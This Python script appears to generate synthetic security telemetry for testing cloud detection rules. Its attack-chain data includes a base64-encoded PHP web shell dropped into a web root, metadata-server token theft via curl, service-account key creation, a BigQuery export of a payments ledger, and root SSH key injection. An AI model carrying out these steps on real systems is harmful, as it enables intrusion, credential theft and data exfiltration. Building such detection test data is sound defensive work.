#!/usr/bin/env python3
"""Rebuild EDGE_APPLIANCE_FOOTHOLD_REENTRY with realistic telemetry (392 events/cycle).

Preserves all 3 custom YARA-L rules, all 3 Curated Detections, and ENTITIES/.
Replaces the thin 16-event logs with 240 AUDITD, 150 GCP_CLOUDAUDIT, and
2 GCP_SECURITYCENTER_THREAT events per cycle, using dedicated routable attacker
IPs (193.142.146.52 for cycle_01, 193.142.146.88 for cycle_02).
"""

import hashlib
import json
import os
import random
from datetime import datetime, timedelta, timezone

BASE_DIR = "."
REGISTRY_PATH = os.path.join(BASE_DIR, "cymbal_registry_v1_prototype.json")
DIST_UC_DIR = os.path.join(BASE_DIR, "dist", "use_cases", "EDGE_APPLIANCE_FOOTHOLD_REENTRY")

CYCLES = {
    "cycle_01": {
        "salt": "557CAA",
        "base_time": datetime(2026, 11, 11, 9, 50, 0, tzinfo=timezone.utc),
        "attacker_ip": "193.142.146.52",
        "admin": {
            "uid": "mahan.a",
            "email": "mahan.a@bank.cymbalgroup.com",
            "workstation": "CYM-BNK-LT-001",
            "ip": "10.110.10.28",
        },
        "key_id": "cf874b5e5280f1ab372a5bd7a71a2c1c2da9f34c",
        "finding_dormant": "9b0aeebe267bc0a08c821d9867459fd8",
        "finding_leaked": "d32c938796986a04f30830de61c9ad3e",
        "seed": 20261111,
    },
    "cycle_02": {
        "salt": "D6792D",
        "base_time": datetime(2026, 11, 18, 9, 50, 0, tzinfo=timezone.utc),
        "attacker_ip": "193.142.146.88",
        "admin": {
            "uid": "noam.b",
            "email": "noam.b@bank.cymbalgroup.com",
            "workstation": "CYM-BNK-LT-002",
            "ip": "10.110.10.29",
        },
        "key_id": "a492e17c9104f2bc8813de45a902b7e1c4d8f219",
        "finding_dormant": "4c81e2ab7109d43f91b20c64e15a83d2",
        "finding_leaked": "8e17f903c4b26d18a50f39e7c2d146b0",
        "seed": 20261118,
    },
}

EDGE_HOST = "cym-bank-bq-runner01"
EDGE_FQDN = "cym-bank-bq-runner01.c.cymbal-bank-prod.internal"
EDGE_IP = "10.110.20.15"
PROJECT_ID = "cymbal-bank-prod"
PROJECT_NUMBER = "918273645011"
DORMANT_SA = "sa-bq-treasury-etl@cymbal-bank-prod.iam.gserviceaccount.com"
DEFAULT_COMPUTE_SA = "918273645011-compute@developer.gserviceaccount.com"


def load_bank_users():
    with open(REGISTRY_PATH, "r", encoding="utf-8") as f:
        reg = json.load(f)
    users = []
    for uid, u in reg.get("users", {}).items():
        email = u.get("email", "")
        if email.endswith("@bank.cymbalgroup.com"):
            users.append(email)
    return sorted(users)


def hex_proctitle(text: str) -> str:
    return text.encode("utf-8").hex().upper()


def make_auditd_line(
    dt: datetime,
    serial: int,
    pid: int,
    ppid: int,
    uid: int,
    comm: str,
    proctitle_str: str,
    key: str,
    argv: list[str],
) -> str:
    # Format matches Chronicle AUDITD prebuilt parser:
    # <182>Nov 11 10:15:00 host audispd: node=host type=SYSCALL msg=audit(epoch.ms:serial): ... type=EXECVE msg=audit(...): argc=N a0="..." ...
    syslog_ts = dt.strftime("%b %d %H:%M:%S")
    epoch = f"{int(dt.timestamp())}.{int(dt.microsecond / 1000):03d}"
    pt_hex = hex_proctitle(proctitle_str)
    execve_args = " ".join(f'a{i}="{arg}"' for i, arg in enumerate(argv))
    return (
        f"<182>{syslog_ts} {EDGE_FQDN} audispd: node={EDGE_FQDN} "
        f"type=SYSCALL msg=audit({epoch}:{serial}): arch=c000003e syscall=59 "
        f"success=yes exit=0 a0=7f9a10 a1=7f9b20 a2=7f9c30 a3=0 items=1 "
        f"ppid={ppid} pid={pid} auid=4294967295 uid={uid} gid={uid} "
        f"euid={uid} suid={uid} fsuid={uid} egid={uid} sgid={uid} fsgid={uid} "
        f'tty=(none) ses=4294967295 comm="{comm}" proctitle={pt_hex} '
        f'subj=unconfined key="{key}" '
        f"type=EXECVE msg=audit({epoch}:{serial}): argc={len(argv)} {execve_args}"
    )


def build_auditd_events(cfg: dict, rng: random.Random) -> list[str]:
    base = cfg["base_time"]  # 09:50:00Z
    salt_lower = cfg["salt"].lower()
    webshell_path = f"/var/www/html/portal_health_{salt_lower}.php"
    attack_t0 = base + timedelta(minutes=25)  # 10:15:00Z

    records: list[tuple[datetime, str]] = []
    serial = 88000
    pid = 9100

    # --- 18 attack-chain AUDITD events (10:14:52Z - 10:19:45Z) ---
    # All spawned from nginx worker (ppid=1420, uid=33 www-data, proctitle=/usr/sbin/nginx)
    attack_cmds = [
        (-8, "sh", "/usr/sbin/nginx", "edge_webshell", ["sh", "-c", "uname -a"]),
        (0, "sh", "/usr/sbin/nginx", "edge_webshell", [
            "sh", "-c",
            f"echo PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+ | base64 -d > {webshell_path}",
        ]),
        (3, "sh", "/usr/sbin/nginx", "edge_webshell", ["chmod", "644", webshell_path]),
        (4, "sh", "/usr/sbin/nginx", "edge_webshell", ["whoami"]),
        (7, "sh", "/usr/sbin/nginx", "edge_webshell", ["id"]),
        (10, "sh", "/usr/sbin/nginx", "edge_webshell", ["hostname", "-f"]),
        (12, "sh", "/usr/sbin/nginx", "edge_webshell", ["cat", "/etc/passwd"]),
        (15, "sh", "/usr/sbin/nginx", "edge_webshell", ["ip", "addr", "show"]),
        (18, "sh", "/usr/sbin/nginx", "edge_webshell", ["find", "/var/www/html", "-name", "*.php"]),
        (21, "sh", "/usr/sbin/nginx", "edge_webshell", ["env"]),
        (25, "sh", "/usr/sbin/nginx", "edge_webshell", [
            "curl", "-s", "-H",
            "Metadata-Flavor: Google http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        ]),
        (28, "sh", "/usr/sbin/nginx", "edge_webshell", [
            "curl", "-s", "-H",
            "Metadata-Flavor: Google http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes",
        ]),
        (31, "sh", "/usr/sbin/nginx", "edge_webshell", [
            "gcloud", "iam", "service-accounts", "list", f"--project={PROJECT_ID}",
        ]),
        (34, "sh", "/usr/sbin/nginx", "edge_webshell", [
            "gcloud", "iam", "service-accounts", "keys", "create",
            f"/tmp/dormant_sa_{salt_lower}.json --iam-account={DORMANT_SA}",
        ]),
        (38, "sh", "/usr/sbin/nginx", "edge_webshell", ["cat", f"/tmp/dormant_sa_{salt_lower}.json"]),
        (42, "sh", "/usr/sbin/nginx", "edge_webshell", ["grep", "-rn", "PRIVATE_KEY /var/www/html"]),
        (48, "sh", "/usr/sbin/nginx", "edge_webshell", ["rm", "-f", f"/tmp/dormant_sa_{salt_lower}.json"]),
        (280, "sh", "/usr/sbin/nginx", "edge_webshell", ["ls", "-la", "/root/.ssh"]),
    ]

    for offset_s, comm, ptitle, key, argv in attack_cmds:
        serial += 1
        pid += rng.randint(1, 5)
        dt = attack_t0 + timedelta(seconds=offset_s, microseconds=412000)
        records.append((dt, make_auditd_line(dt, serial, pid, 1420, 33, comm, ptitle, key, argv)))

    # --- 222 benign Debian 12 operational commands (09:50:00Z - 10:24:55Z) ---
    benign_templates = [
        (0, 1, "systemd-journal", "/lib/systemd/systemd", "sys_ops", ["systemctl", "is-active", "nginx"]),
        (0, 1, "systemd-journal", "/lib/systemd/systemd", "sys_ops", ["systemctl", "is-active", "google-guest-agent"]),
        (0, 812, "cron", "/usr/sbin/cron", "cron_job", ["run-parts", "--report", "/etc/cron.hourly"]),
        (0, 812, "logrotate", "/usr/sbin/logrotate", "sys_ops", ["logrotate", "/etc/logrotate.d/nginx"]),
        (1001, 1650, "python3", "/usr/bin/python3", "etl_ops", ["python3", "/opt/cymbal/treasury_etl/reconcile_fx.py", "--window=15m"]),
        (1001, 1650, "python3", "/usr/bin/python3", "etl_ops", ["python3", "/opt/cymbal/treasury_etl/check_bq_watermark.py", "--dataset=treasury_reporting"]),
        (1001, 1650, "python3", "/usr/bin/python3", "etl_ops", ["python3", "/opt/cymbal/treasury_etl/export_gl_summary.py", "--dry-run"]),
        (1001, 1650, "bq", "/usr/bin/python3", "etl_ops", ["bq", "show", "--format=json", f"{PROJECT_ID}:treasury_reporting.fx_rates_daily"]),
        (0, 1105, "node_exporter", "/usr/bin/prometheus-node-exporter", "metrics", ["df", "-h", "/var/lib/bq_staging"]),
        (0, 1105, "node_exporter", "/usr/bin/prometheus-node-exporter", "metrics", ["free", "-m"]),
        (0, 1105, "node_exporter", "/usr/bin/prometheus-node-exporter", "metrics", ["uptime"]),
        (0, 950, "google_guest_ag", "/usr/bin/google_guest_agent", "gcp_agent", ["ip", "route", "show", "table", "local"]),
        (0, 950, "google_osconfig", "/usr/bin/google_osconfig_agent", "gcp_agent", ["dpkg-query", "-W", "-f=${Package} ${Version}"]),
        (0, 812, "nginx", "/usr/sbin/nginx", "web_ops", ["nginx", "-t", "-c", "/etc/nginx/nginx.conf"]),
        (1001, 1650, "curl", "/usr/bin/python3", "health_check", ["curl", "-sf", "http://127.0.0.1:8080/healthz"]),
        (0, 812, "journalctl", "/usr/sbin/cron", "sys_ops", ["journalctl", "-u", "nginx", "--since", "5 minutes ago", "-n", "20"]),
        (1001, 1650, "gzip", "/usr/bin/python3", "etl_ops", ["gzip", "-k", "/var/log/cymbal/etl_batch.log"]),
        (0, 950, "chronyc", "/usr/sbin/chronyd", "sys_ops", ["chronyc", "tracking"]),
    ]

    benign_count = 240 - len(attack_cmds)
    for i in range(benign_count):
        serial += 1
        pid += rng.randint(1, 7)
        offset_s = int((i / benign_count) * 2090) + rng.randint(0, 6)
        dt = base + timedelta(seconds=offset_s, microseconds=rng.randint(10000, 980000))
        uid, ppid, comm, ptitle, key, argv = benign_templates[i % len(benign_templates)]
        records.append((dt, make_auditd_line(dt, serial, pid, ppid, uid, comm, ptitle, key, argv)))

    records.sort(key=lambda x: x[0])
    return [line for _, line in records]


def make_insert_id(seed_str: str) -> str:
    return hashlib.sha256(seed_str.encode("utf-8")).hexdigest()[:16]


def make_cloudaudit_event(
    dt: datetime,
    principal_email: str,
    caller_ip: str,
    user_agent: str,
    service_name: str,
    method_name: str,
    resource_name: str,
    resource_type: str,
    log_suffix: str,
    request_obj: dict,
    sa_key_name: str | None = None,
    seed_tag: str = "",
) -> dict:
    ts = dt.strftime("%Y-%m-%dT%H:%M:%S.000000Z")
    auth_info = {"principalEmail": principal_email}
    if sa_key_name:
        auth_info["serviceAccountKeyName"] = sa_key_name
    return {
        "protoPayload": {
            "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
            "status": {},
            "authenticationInfo": auth_info,
            "requestMetadata": {
                "callerIp": caller_ip,
                "callerSuppliedUserAgent": user_agent,
                "requestAttributes": {"time": ts, "auth": {}},
                "destinationAttributes": {},
            },
            "serviceName": service_name,
            "methodName": method_name,
            "resourceName": resource_name,
            "request": request_obj,
        },
        "insertId": make_insert_id(f"{ts}:{method_name}:{resource_name}:{seed_tag}"),
        "resource": {"type": resource_type, "labels": {"project_id": PROJECT_ID}},
        "timestamp": ts,
        "severity": "NOTICE",
        "logName": f"projects/{PROJECT_ID}/logs/cloudaudit.googleapis.com%2F{log_suffix}",
        "receiveTimestamp": ts,
    }


def build_cloudaudit_events(cfg: dict, bank_users: list[str], rng: random.Random) -> list[str]:
    base = cfg["base_time"]  # 09:50:00Z
    attack_t0 = base + timedelta(minutes=25)  # 10:15:00Z
    salt = cfg["salt"]
    salt_lower = salt.lower()
    attacker_ip = cfg["attacker_ip"]
    admin_email = cfg["admin"]["email"]
    sa_key_full = f"//iam.googleapis.com/projects/{PROJECT_ID}/serviceAccounts/{DORMANT_SA}/keys/{cfg['key_id']}"
    bucket = f"cymbal-bank-core-ledger-{salt_lower}"
    ua_attacker = "gcloud-python/1.42.0 google-api-python-client/2.120.0"

    records: list[tuple[datetime, dict]] = []

    # --- 12 attack-chain GCP_CLOUDAUDIT events ---
    attack_specs = [
        # 1. Dormant SA key created from compromised edge host (Rule 2 + Curated SCC pair)
        (35, admin_email, EDGE_IP, "curl/8.5.0", "iam.googleapis.com",
         "google.iam.admin.v1.CreateServiceAccountKey",
         f"projects/{PROJECT_ID}/serviceAccounts/{DORMANT_SA}",
         "service_account", "activity",
         {
             "@type": "type.googleapis.com/google.iam.admin.v1.CreateServiceAccountKeyRequest",
             "name": f"projects/{PROJECT_ID}/serviceAccounts/{DORMANT_SA}",
             "privateKeyType": "TYPE_GOOGLE_CREDENTIALS_FILE",
             "keyAlgorithm": "KEY_ALG_RSA_2048",
         }, sa_key_full),
        # 2. External re-entry using leaked/unrotated SA key
        (180, DORMANT_SA, attacker_ip, ua_attacker, "iamcredentials.googleapis.com",
         "GenerateAccessToken",
         f"projects/{PROJECT_ID}/serviceAccounts/{DORMANT_SA}",
         "service_account", "activity",
         {"name": f"projects/{PROJECT_ID}/serviceAccounts/{DORMANT_SA}", "scope": ["https://www.googleapis.com/auth/cloud-platform"]},
         sa_key_full),
        (190, DORMANT_SA, attacker_ip, ua_attacker, "storage.googleapis.com",
         "storage.buckets.list",
         f"projects/{PROJECT_ID}",
         "gcs_bucket", "data_access",
         {"project": PROJECT_ID}, sa_key_full),
        (195, DORMANT_SA, attacker_ip, ua_attacker, "storage.googleapis.com",
         "storage.buckets.getIamPolicy",
         f"projects/_/buckets/{bucket}",
         "gce_instance", "activity",
         {"bucket": bucket}, sa_key_full),
        (210, DORMANT_SA, attacker_ip, ua_attacker, "storage.googleapis.com",
         "storage.objects.list",
         f"projects/_/buckets/{bucket}",
         "gce_instance", "activity",
         {"bucket": bucket}, sa_key_full),
        (220, DORMANT_SA, attacker_ip, ua_attacker, "storage.googleapis.com",
         "storage.objects.get",
         f"projects/_/buckets/{bucket}/objects/settlement_keys_manifest.json",
         "gcs_bucket", "data_access",
         {"bucket": bucket, "object": "settlement_keys_manifest.json"}, sa_key_full),
        (230, DORMANT_SA, attacker_ip, ua_attacker, "bigquery.googleapis.com",
         "google.cloud.bigquery.v2.TableService.ListTables",
         f"projects/{PROJECT_ID}/datasets/core_settlement",
         "bigquery_dataset", "data_access",
         {"datasetId": "core_settlement"}, sa_key_full),
        (240, DORMANT_SA, attacker_ip, ua_attacker, "bigquery.googleapis.com",
         "google.cloud.bigquery.v2.JobService.InsertJob",
         f"projects/{PROJECT_ID}/datasets/core_settlement/tables/swift_wire_ledger",
         "gce_instance", "activity",
         {"extract": {"destinationUri": f"gs://{bucket}/export_{salt_lower}.csv"}},
         sa_key_full),
        (252, DORMANT_SA, attacker_ip, ua_attacker, "storage.googleapis.com",
         "storage.objects.list",
         f"projects/_/buckets/{bucket}",
         "gce_instance", "activity",
         {"bucket": bucket, "prefix": f"export_{salt_lower}"}, sa_key_full),
        (258, DORMANT_SA, attacker_ip, ua_attacker, "storage.googleapis.com",
         "storage.objects.get",
         f"projects/_/buckets/{bucket}/objects/export_{salt_lower}.csv",
         "gcs_bucket", "data_access",
         {"bucket": bucket, "object": f"export_{salt_lower}.csv"}, sa_key_full),
        (264, DORMANT_SA, attacker_ip, ua_attacker, "compute.googleapis.com",
         "v1.compute.instances.get",
         f"projects/{PROJECT_ID}/zones/us-central1-a/instances/{EDGE_HOST}",
         "gce_instance", "data_access",
         {"instance": EDGE_HOST, "zone": "us-central1-a"}, sa_key_full),
        (270, DORMANT_SA, attacker_ip, ua_attacker, "compute.googleapis.com",
         "v1.compute.instances.setMetadata",
         f"projects/{PROJECT_ID}/zones/us-central1-a/instances/{EDGE_HOST}",
         "gce_instance", "activity",
         {"items": [{"key": "ssh-keys", "value": f"root:ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFootholdReentry{salt}"}]},
         sa_key_full),
    ]

    for idx, (offset_s, princ, ip, ua, svc, method, res, rtype, lsuf, req_obj, key_nm) in enumerate(attack_specs):
        dt = attack_t0 + timedelta(seconds=offset_s)
        ev = make_cloudaudit_event(
            dt, princ, ip, ua, svc, method, res, rtype, lsuf, req_obj,
            sa_key_name=key_nm, seed_tag=f"atk-{salt}-{idx}",
        )
        records.append((dt, ev))

    # --- 138 benign GCP_CLOUDAUDIT events in cymbal-bank-prod ---
    # Uses DEFAULT_COMPUTE_SA (from EDGE_IP) and Cymbal Bank engineers (from 203.0.113.10-35).
    # Never uses DORMANT_SA and never calls CreateServiceAccountKey.
    benign_users = [u for u in bank_users if u != admin_email] or ["amal.c@bank.cymbalgroup.com"]
    benign_ops = [
        ("bigquery.googleapis.com", "google.cloud.bigquery.v2.DatasetService.GetDataset",
         f"projects/{PROJECT_ID}/datasets/treasury_reporting", "bigquery_dataset", "data_access",
         {"datasetId": "treasury_reporting"}),
        ("bigquery.googleapis.com", "google.cloud.bigquery.v2.TableService.ListTables",
         f"projects/{PROJECT_ID}/datasets/treasury_reporting", "bigquery_dataset", "data_access",
         {"datasetId": "treasury_reporting"}),
        ("storage.googleapis.com", "storage.objects.get",
         f"projects/_/buckets/cymbal-bank-fx-rates/objects/daily_ecb_rates.parquet", "gcs_bucket", "data_access",
         {"bucket": "cymbal-bank-fx-rates", "object": "daily_ecb_rates.parquet"}),
        ("storage.googleapis.com", "storage.buckets.get",
         f"projects/_/buckets/cymbal-bank-fx-rates", "gcs_bucket", "data_access",
         {"bucket": "cymbal-bank-fx-rates"}),
        ("compute.googleapis.com", "v1.compute.instances.list",
         f"projects/{PROJECT_ID}/zones/us-central1-a", "gce_instance", "data_access",
         {"zone": "us-central1-a"}),
        ("monitoring.googleapis.com", "google.monitoring.v3.MetricService.ListTimeSeries",
         f"projects/{PROJECT_ID}", "audited_resource", "data_access",
         {"filter": 'metric.type="compute.googleapis.com/instance/cpu/utilization"'}),
        ("logging.googleapis.com", "google.logging.v2.ConfigServiceV2.ListSinks",
         f"projects/{PROJECT_ID}", "audited_resource", "data_access",
         {"parent": f"projects/{PROJECT_ID}"}),
        ("cloudresourcemanager.googleapis.com", "google.cloud.resourcemanager.v1.Projects.GetProject",
         f"projects/{PROJECT_ID}", "project", "data_access",
         {"projectId": PROJECT_ID}),
    ]

    benign_count = 150 - len(attack_specs)
    for i in range(benign_count):
        offset_s = int((i / benign_count) * 2085) + rng.randint(0, 8)
        dt = base + timedelta(seconds=offset_s)
        svc, method, res, rtype, lsuf, req_obj = benign_ops[i % len(benign_ops)]
        if i % 3 == 0:
            princ = DEFAULT_COMPUTE_SA
            ip = EDGE_IP
            ua = "google-cloud-sdk gcloud/498.0.0"
        else:
            princ = benign_users[i % len(benign_users)]
            ip = f"203.0.113.{10 + (i % 26)}"
            ua = "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) CloudConsole/1.0"
        ev = make_cloudaudit_event(
            dt, princ, ip, ua, svc, method, res, rtype, lsuf, req_obj,
            sa_key_name=None, seed_tag=f"ben-{salt}-{i}",
        )
        records.append((dt, ev))

    records.sort(key=lambda x: x[0])
    return [json.dumps(ev, separators=(",", ":")) for _, ev in records]


def build_scc_events(cfg: dict) -> list[str]:
    attack_t0 = cfg["base_time"] + timedelta(minutes=25)  # 10:15:00Z
    f1 = cfg["finding_dormant"]
    f2 = cfg["finding_leaked"]
    key_id = cfg["key_id"]

    t1_evt = (attack_t0 + timedelta(seconds=45)).strftime("%Y-%m-%dT%H:%M:%S.412859102Z")
    t1_crt = (attack_t0 + timedelta(seconds=47)).strftime("%Y-%m-%dT%H:%M:%S.000Z")
    t2_evt = (attack_t0 + timedelta(seconds=190)).strftime("%Y-%m-%dT%H:%M:%S.412859102Z")
    t2_crt = (attack_t0 + timedelta(seconds=192)).strftime("%Y-%m-%dT%H:%M:%S.000Z")

    findings = [
        {
            "name": f"organizations/65929162616/sources/9571806398908373718/findings/{f1}",
            "parent": "organizations/65929162616/sources/9571806398908373718",
            "resourceName": f"//iam.googleapis.com/projects/{PROJECT_ID}/serviceAccounts/{DORMANT_SA}",
            "state": "ACTIVE",
            "category": "Initial Access: Dormant Service Account Key Created",
            "securityMarks": {
                "name": f"organizations/65929162616/sources/9571806398908373718/findings/{f1}/securityMarks"
            },
            "eventTime": t1_evt,
            "createTime": t1_crt,
            "severity": "HIGH",
            "canonicalName": f"projects/{PROJECT_NUMBER}/sources/9571806398908373718/findings/{f1}",
            "mute": "UNDEFINED",
            "findingClass": "THREAT",
            "mitreAttack": {"version": "15"},
            "parentDisplayName": "Event Threat Detection",
        },
        {
            "name": f"organizations/65929162616/sources/9571806398908373718/findings/{f2}",
            "parent": "organizations/65929162616/sources/9571806398908373718",
            "resourceName": f"//iam.googleapis.com/projects/{PROJECT_ID}/serviceAccounts/{DORMANT_SA}/keys/{key_id}",
            "state": "ACTIVE",
            "category": "Initial Access: Leaked Service Account Key Used",
            "securityMarks": {
                "name": f"organizations/65929162616/sources/9571806398908373718/findings/{f2}/securityMarks"
            },
            "eventTime": t2_evt,
            "createTime": t2_crt,
            "severity": "CRITICAL",
            "canonicalName": f"projects/{PROJECT_NUMBER}/sources/9571806398908373718/findings/{f2}",
            "mute": "UNDEFINED",
            "findingClass": "THREAT",
            "mitreAttack": {"version": "15"},
            "parentDisplayName": "Event Threat Detection",
        },
    ]
    return [json.dumps(f, separators=(",", ":")) for f in findings]


def main():
    bank_users = load_bank_users()
    for cycle_name, cfg in CYCLES.items():
        rng = random.Random(cfg["seed"])
        cycle_dir = os.path.join(DIST_UC_DIR, cycle_name)
        events_dir = os.path.join(cycle_dir, "EVENTS")
        os.makedirs(events_dir, exist_ok=True)

        auditd_lines = build_auditd_events(cfg, rng)
        cloudaudit_lines = build_cloudaudit_events(cfg, bank_users, rng)
        scc_lines = build_scc_events(cfg)

        with open(os.path.join(events_dir, "AUDITD.log"), "w", encoding="utf-8") as f:
            f.write("\n".join(auditd_lines) + "\n")
        with open(os.path.join(events_dir, "GCP_CLOUDAUDIT.log"), "w", encoding="utf-8") as f:
            f.write("\n".join(cloudaudit_lines) + "\n")
        with open(os.path.join(events_dir, "GCP_SECURITYCENTER_THREAT.log"), "w", encoding="utf-8") as f:
            f.write("\n".join(scc_lines) + "\n")

        manifest_path = os.path.join(cycle_dir, "cycle_manifest.json")
        with open(manifest_path, "r", encoding="utf-8") as f:
            manifest = json.load(f)
        manifest["external_reentry_ip"] = cfg["attacker_ip"]
        manifest["attacker_ip"] = cfg["attacker_ip"]
        manifest["counts"]["AUDITD"] = len(auditd_lines)
        manifest["counts"]["GCP_CLOUDAUDIT"] = len(cloudaudit_lines)
        manifest["counts"]["GCP_SECURITYCENTER_THREAT"] = len(scc_lines)
        manifest["event_counts"] = {
            "AUDITD": len(auditd_lines),
            "GCP_CLOUDAUDIT": len(cloudaudit_lines),
            "GCP_SECURITYCENTER_THREAT": len(scc_lines),
        }
        manifest["total_events"] = len(auditd_lines) + len(cloudaudit_lines) + len(scc_lines)
        with open(manifest_path, "w", encoding="utf-8") as f:
            json.dump(manifest, f, indent=2)
            f.write("\n")

        print(
            f"{cycle_name}: AUDITD={len(auditd_lines)}, GCP_CLOUDAUDIT={len(cloudaudit_lines)}, "
            f"GCP_SECURITYCENTER_THREAT={len(scc_lines)}, total={manifest['total_events']}, "
            f"attacker_ip={cfg['attacker_ip']}"
        )


if __name__ == "__main__":
    main()
